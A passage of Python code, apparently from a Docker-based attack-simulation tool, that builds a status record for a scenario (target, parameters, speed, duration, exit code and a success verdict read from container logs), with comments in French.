        target = labels.get(f"{PREFIX}.target", "")
        try:
            raw_params = json.loads(labels.get(f"{PREFIX}.params", "{}") or "{}")
        except json.JSONDecodeError:
            raw_params = {}
        scenario_id = helper.id[:12]
        status = "stopped" if helper.status != "running" and scenario_id in self._stopped else helper.status

        # Verdict de l'attaque (a-t-elle abouti ?), lu dans la sortie une fois terminée.
        result = None
        if status != "running":
            try:
                result = attack_result(attack, helper.logs().decode(errors="replace"))
            except DockerException:
                pass

        return {
            "id": scenario_id,
            "attack": attack_id,
            "name": attack.get("name", attack_id),
            "source": labels.get(f"{PREFIX}.attached", ""),
            "target": target,
            "speed": SPEEDS.get(speed, {}).get("label", speed),
            "params": raw_params,
            "command": command_preview(attack_id, speed, target, raw_params) if attack else "",
            "durationSec": round(ended - began, 1) if began and ended else None,
            "category": labels.get(f"{PREFIX}.category", ""),
            "subcategory": labels.get(f"{PREFIX}.subcategory", ""),
            "started": int(labels.get(f"{PREFIX}.started", "0") or 0),
            # running | exited | stopped (interrompu depuis l'interface)
            "status": status,
            "exitCode": exit_code,
            "result": result,  # {ok, text} ou null
        }